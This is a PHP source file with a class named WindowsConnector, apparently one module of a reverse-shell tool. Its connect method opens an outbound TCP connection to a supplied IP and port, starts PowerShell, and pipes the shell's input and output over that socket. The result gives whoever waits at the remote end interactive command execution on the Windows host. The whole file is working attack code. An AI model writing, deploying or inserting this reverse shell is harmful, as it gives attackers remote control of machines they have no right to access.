<?php

declare(strict_types=1);

final class WindowsConnector
{
    public static function connect(string $ip, string $port): void
    {
        $socket = @stream_socket_client('tcp://' . $ip . ':' . $port, $errno, $errstr);
        if ($socket === false) {
            Common::fail(
                "failed to connect to tcp://{$ip}:{$port}: {$errno} {$errstr}",
                101
            );
        }

        Common::configureBinaryStream($socket);

        $descriptors = [
            0 => ['pipe', 'r'],
            1 => ['pipe', 'w'],
            2 => ['pipe', 'w'],
        ];

        // shortcut: stderr is pumped as a separate pipe (not OS-merged into stdout) because PHP proc_open has no merge redirection.
        $process = @proc_open(['powershell'], $descriptors, $pipes, null, null, ['bypass_shell' => true]);
        if (!is_resource($process) || !isset($pipes[0], $pipes[1], $pipes[2])) {
            @fclose($socket);
            if (isset($pipes[0]) && is_resource($pipes[0])) {
                @fclose($pipes[0]);
            }
            if (isset($pipes[1]) && is_resource($pipes[1])) {
                @fclose($pipes[1]);
            }
            if (isset($pipes[2]) && is_resource($pipes[2])) {
                @fclose($pipes[2]);
            }
            Common::fail(
                "failed to start shell",
                101
            );
        }

        Common::configureBinaryStream($pipes[0]);
        Common::configureBinaryStream($pipes[1]);
        Common::configureBinaryStream($pipes[2]);

        Common::relay([
            [$pipes[1], $socket],
            [$pipes[2], $socket],
            [$socket, $pipes[0]],
        ]);

        @fclose($pipes[0]);
        @fclose($pipes[1]);
        @fclose($pipes[2]);
        @fclose($socket);
        @proc_close($process);
    }
}
